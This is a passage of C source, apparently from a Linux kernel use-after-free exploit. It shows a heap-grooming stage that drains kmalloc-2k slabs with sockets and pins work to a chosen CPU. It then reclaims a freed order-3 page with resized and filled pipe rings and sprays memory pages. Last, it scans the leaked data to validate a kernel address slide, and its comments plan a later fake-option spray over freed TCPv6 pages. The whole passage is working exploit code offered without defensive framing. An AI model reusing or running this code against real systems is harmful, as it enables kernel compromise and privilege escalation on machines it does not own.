		const char *de = getenv("LEAK_DRAIN_2K");
		uint64_t d_end;
		unsigned int w;

		if (de)
			wanted = strtoul(de, NULL, 0);
		error_number = full_spread_start(&spread, &drain, wanted,
						 stage->pipes,
						 stage->pipes_made,
						 stage->race.q_lane_cpu,
						 stage->aux.rx,
						 early_reclaim ? 1 : 0);
		if (error_number != 0) {
			full_2k_drain_destroy(&drain);
			distinct_quarantine("leak spread 2k drain start failed",
					    false);
		}
		drain.count = spread.drain_total;
		d_end = monotonic_ns() + UINT64_C(10000000000);
		while (atomic_load_explicit(&spread.total_drained,
					    memory_order_acquire) < drain.count &&
		       atomic_load_explicit(&spread.abort,
					    memory_order_acquire) == 0 &&
		       monotonic_ns() < d_end && !stopping())
			usleep(200);
		if (atomic_load_explicit(&spread.abort,
					 memory_order_acquire) != 0 ||
		    atomic_load_explicit(&spread.total_drained,
					 memory_order_acquire) < drain.count) {
			unsigned int got = atomic_load_explicit(
				&spread.total_drained, memory_order_relaxed);

			atomic_store_explicit(&spread.abort, 1,
					      memory_order_release);
			distinct_futex_wake(&spread.resize_go);
			full_spread_join(&spread);
			full_2k_drain_close_now(&drain);
			fprintf(stderr,
				"LEAKSPREAD_DRAIN_FAIL got=%u want=%u\n",
				got, spread.drain_total);
			distinct_quarantine("leak spread 2k drain failed", false);
		}
		fprintf(stderr,
			"LEAKSPREAD_DRAIN total=%u workers=%u\n",
			drain.count, FULL_SPREAD_WORKERS);
		(void)w;
	}
	if (early_reclaim) {
		/* Unpinned path.  The drain has already run; when the spread
		 * workers are used, consume_exact() and the first pipe resizes
		 * run inside a worker on q_lane_cpu (the L skb's alloc_cpu).
		 * skb_attempt_defer_free() would otherwise queue the consumed
		 * skb onto alloc_cpu's softnet defer list when the consumer
		 * runs elsewhere, so only a consume on that CPU drops the
		 * last order-3 page reference synchronously into its PCP. */
		struct slabinfo_stat k2_diag;
		int k2_diag_ok = 0;
		int k2_diag_cpu = -1;
		int fast_cpu = -1;
		int fast_end = -1;
		unsigned int fast_ok = 0;
		unsigned int fast_migrated = 0;

		if (getenv("UAR_DIAG_DRAIN")) {
			k2_diag_cpu = sched_getcpu();
			k2_diag_ok = slabinfo_read("kmalloc-2k", &k2_diag) == 0;
		}
		if (!use_spread) {
			early_cpu_before = sched_getcpu();
			error_number = consume_exact(stage->aux.rx,
						     FULL_LEAK_LOST_SIZE);
			if (error_number != 0)
				distinct_quarantine("leak L consume failed",
						    false);
			early_cpu_after = sched_getcpu();
			stage->pipes_resized = full_resize_leak_pipes(
				stage->pipes, stage->pipes_made);
		} else {
			uint64_t f_end = monotonic_ns() + UINT64_C(3500000000);

			/* Every drain worker must stop allocating before
			 * consume_exact() frees the page; a late setsockopt on
			 * target_cpu could turn it into an ipv6_txoptions slab
			 * instead of pipe rings. */
			while (atomic_load_explicit(&spread.drain_done,
						    memory_order_acquire) <
				       spread.workers_started &&
			       atomic_load_explicit(&spread.abort,
						    memory_order_acquire) == 0 &&
			       monotonic_ns() < f_end && !stopping())
				usleep(100);
			atomic_store_explicit(&spread.consume_go, 1,
					      memory_order_release);
			distinct_futex_wake(&spread.consume_go);
			f_end = monotonic_ns() + UINT64_C(3500000000);
			while (atomic_load_explicit(&spread.fast_done,
						    memory_order_acquire) == 0 &&
			       atomic_load_explicit(&spread.abort,
						    memory_order_acquire) == 0 &&
			       monotonic_ns() < f_end && !stopping())
				usleep(100);
			if (atomic_load_explicit(&spread.fast_done,
						 memory_order_acquire) == 0) {
				atomic_store_explicit(&spread.abort, 1,
						      memory_order_release);
				distinct_futex_wake(&spread.consume_go);
				distinct_futex_wake(&spread.resize_go);
				full_spread_join(&spread);
				distinct_quarantine(
					"leak target-CPU consume worker missed",
					false);
			}
			full_spread_join(&spread);
			stage->pipes_resized = atomic_load_explicit(
				&spread.resized, memory_order_acquire);
			early_cpu_before = spread.fast_cpu;
			early_cpu_after = spread.fast_end;
			fast_cpu = spread.fast_cpu;
			fast_end = spread.fast_end;
			fast_ok = spread.fast_ok;
			fast_migrated = spread.fast_migrated;
			error_number = atomic_load_explicit(
				&spread.fast_err, memory_order_acquire);
			if (error_number != 0)
				distinct_quarantine("leak L consume failed",
						    false);
		}
		fprintf(stderr, "LEAKMARK drain2k=%u\n", drain.count);
		fprintf(stderr, "LEAKEARLY_CONSUME before=%d after=%d\n",
			early_cpu_before, early_cpu_after);
		if (k2_diag_ok)
			fprintf(stderr,
				"LEAKSLAB_DIAG before_pipes active=%lu num=%lu slabs=%lu cpu=%d\n",
				k2_diag.active_objs, k2_diag.num_objs,
				k2_diag.slabs, k2_diag_cpu);
		{
			unsigned int armem = 0, ablk = 0;
			const char *pe = getenv("UAR_POST2K");

			(void)read_socket_meminfo(stage->aux.rx, &armem, &ablk);
			fprintf(stderr, "LEAKEARLY_AUXRMEM rmem=%u bl=%u\n",
				armem, ablk);
			if (pe != NULL && pe[0] != '\0' &&
			    strtoul(pe, NULL, 0) != 0)
				(void)full_post2k_spread(strtoul(pe, NULL, 0));
		}
		if (use_spread) {
			fprintf(stderr,
				"LEAKSPREAD_DRAIN total=%u workers=%u\n",
				drain.count, FULL_SPREAD_WORKERS);
			fprintf(stderr,
				"LEAKSPREAD_RESIZE total=%u per_cpu=%u/%u/%u/%u/%u/%u/%u/%u fast_cpu=%d fast_end=%d fast_ok=%u fast_mig=%u target=%d\n",
				stage->pipes_resized,
				atomic_load_explicit(&spread.resize_cpu[0], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[1], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[2], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[3], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[4], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[5], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[6], memory_order_relaxed),
				atomic_load_explicit(&spread.resize_cpu[7], memory_order_relaxed),
				fast_cpu, fast_end, fast_ok, fast_migrated,
				spread.target_cpu);
			fprintf(stderr,
				"LEAKCONSUME target=%d before=%d after=%d fast_err=%d\n",
				spread.target_cpu, spread.consume_cpu_before,
				spread.consume_cpu_after,
				atomic_load_explicit(&spread.fast_err,
						     memory_order_relaxed));
		}
		fprintf(stderr, "LEAKMARK ack\n");
		time_mark("A_acked");
		if (getenv("CLOSE_AUXTX") && stage->aux.tx >= 0) {
			(void)close(stage->aux.tx);
			stage->aux.tx = -1;
			fprintf(stderr, "LEAKMARK aux_tx_closed\n");
		}
	}
	if (!early_reclaim) {
	fprintf(stderr, "LEAKMARK drain2k=%u\n", drain.count);
	time_mark("A_drain2k");
	{
		struct slabinfo_stat dstat;

		if (slabinfo_read("kmalloc-2k", &dstat) == 0)
			fprintf(stderr,
				"LEAKSLAB after_drain k2 active=%lu num=%lu slabs=%lu cpu=%d\n",
				dstat.active_objs, dstat.num_objs,
				dstat.slabs, sched_getcpu());
	}
	{
		int consume_cpu_before = sched_getcpu();

		error_number = consume_exact(stage->aux.rx,
					     FULL_LEAK_LOST_SIZE);
		if (error_number != 0) {
			if (use_spread) {
				atomic_store_explicit(&spread.abort, 1,
						      memory_order_release);
				distinct_futex_wake(&spread.resize_go);
				full_spread_join(&spread);
			}
			distinct_quarantine("leak L consume failed", false);
		}
		if (use_spread)
			fprintf(stderr, "LEAKSPREAD_CONSUME before=%d after=%d\n",
				consume_cpu_before, sched_getcpu());
	}
	fprintf(stderr, "LEAKMARK ack\n");
	time_mark("A_acked");
	if (!use_spread) {
		if (getenv("CLOSE_AUXTX") && stage->aux.tx >= 0) {
			(void)close(stage->aux.tx);
			stage->aux.tx = -1;
			fprintf(stderr, "LEAKMARK aux_tx_closed\n");
		}
		if (getenv("SPRAY_PAGES")) {
			unsigned long n = strtoul(getenv("SPRAY_PAGES"), NULL, 0);
			static void *spray_hold;
			size_t len = n * 4096UL;
			unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
						MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (p != MAP_FAILED) {
				for (size_t k = 0; k < len; k += 4096UL) p[k] = 0x5a;
				spray_hold = p;
				fprintf(stderr, "LEAKMARK sprayed_pages=%lu\n", n);
			}
		}
		stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
							      stage->pipes_made);
	} else {
		unsigned int fast = stage->pipes_made < 8U ?
			stage->pipes_made : 8U;
		unsigned int ri, ok = 0;
		int fast_cpu = sched_getcpu();

		for (ri = 0; ri < fast; ri++) {
			int size;

			do {
				size = fcntl(stage->pipes[ri][1], F_SETPIPE_SZ,
					     FULL_LEAK_PIPE_SIZE);
			} while (size < 0 && errno == EINTR);
			if (size != (int)FULL_LEAK_PIPE_SIZE)
				break;
			ok++;
		}
		if (fast_cpu >= 0 && fast_cpu < 8)
			atomic_fetch_add_explicit(&spread.resize_cpu[fast_cpu],
						  ok, memory_order_relaxed);
		atomic_store_explicit(&spread.next_pipe, fast,
				      memory_order_relaxed);
		atomic_store_explicit(&spread.resized, ok,
				      memory_order_relaxed);
		atomic_store_explicit(&spread.resize_go, 1,
				      memory_order_release);
		distinct_futex_wake(&spread.resize_go);
		full_spread_join(&spread);
		stage->pipes_resized = atomic_load_explicit(
			&spread.resized, memory_order_acquire);
		fprintf(stderr,
			"LEAKSPREAD_RESIZE fast_cpu=%d fast_ok=%u total=%u per_cpu=%u/%u/%u/%u/%u/%u/%u/%u\n",
			fast_cpu, ok, stage->pipes_resized,
			atomic_load_explicit(&spread.resize_cpu[0], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[1], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[2], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[3], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[4], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[5], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[6], memory_order_relaxed),
			atomic_load_explicit(&spread.resize_cpu[7], memory_order_relaxed));
		if (getenv("CLOSE_AUXTX") && stage->aux.tx >= 0) {
			(void)close(stage->aux.tx);
			stage->aux.tx = -1;
			fprintf(stderr, "LEAKMARK aux_tx_closed\n");
		}
		if (getenv("SPRAY_PAGES")) {
			unsigned long n = strtoul(getenv("SPRAY_PAGES"), NULL, 0);
			static void *spray_hold;
			size_t len = n * 4096UL;
			unsigned char *p = mmap(NULL, len, PROT_READ | PROT_WRITE,
						MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
			if (p != MAP_FAILED) {
				for (size_t k = 0; k < len; k += 4096UL) p[k] = 0x5a;
				spray_hold = p;
				fprintf(stderr, "LEAKMARK sprayed_pages=%lu\n", n);
			}
		}
	}
	}
	if (stage->pipes_resized != stage->pipes_made)
		distinct_quarantine("128KiB pipe ring resize failed", false);
	{
		struct slabinfo_stat dstat;

		if (slabinfo_read("kmalloc-2k", &dstat) == 0)
			fprintf(stderr,
				"LEAKSLAB after_resize pipes=%u k2 active=%lu num=%lu slabs=%lu cpu=%d\n",
				stage->pipes_resized, dstat.active_objs,
				dstat.num_objs, dstat.slabs, sched_getcpu());
	}
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_made);
	if (stage->pipes_filled != stage->pipes_made)
		distinct_quarantine("leak pipe spray allocation failed", false);
	fprintf(stderr, "LEAKMARK pipes_filled\n");
	time_mark("A_pipes_filled");
	if (getenv("UAR_FSYNC_BEFORE_SCAN")) {
		(void)fsync(1);
		(void)fsync(2);
	}

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	fprintf(stderr, "LEAKMARK scan_done\n");
	time_mark("A_scan_done");
	if (error_number != 0) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("failed leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("failed leak pipe close incomplete",
					    false);
		full_2k_drain_destroy(&drain);
		decoy_dispose_after_purge(&stage->decoys);
		return false;
	}
	if (!distinct_validate_slide(candidate, validated_slide)) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("invalid leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("invalid leak pipe close incomplete",
					    false);
		full_2k_drain_destroy(&drain);
		decoy_dispose_after_purge(&stage->decoys);
		return false;
	}
	stage->pipes_retired = full_retire_failed_leak_pipes(
		stage->pipes, stage->pipes_made);
	if (stage->pipes_retired != stage->pipes_made)
		distinct_quarantine("valid leak ring retirement incomplete",
				    false);
	{
		unsigned int retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);

		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
	}
	/* Keep the successful stage's kmalloc-2k drain objects alive through
	 * the 143466 hybrid stage.  Closing these 18432 sockets frees ~18k
	 * ipv6_txoptions via kfree_rcu, so the hybrid fake-option spray would
	 * be satisfied from that free pool instead of allocating fresh
	 * kmalloc-2k order-3 slabs over the freed TCPv6 parent pages (leaving
	 * most child stale-pinet6 pages unarmed/garbage -> page fault panic
	 * on close).  RLIMIT_NOFILE is raised to its 524288 hard limit, so
	 * leaving these fds open is safe. */
	if (drain.fds != NULL) {
		free(drain.fds);
		drain.fds = NULL;
	}
	drain.count = 0;
	stage->candidate_valid = true;
	decoy_dispose_after_purge(&stage->decoys);
	time_mark("A_success");
	return true;
}

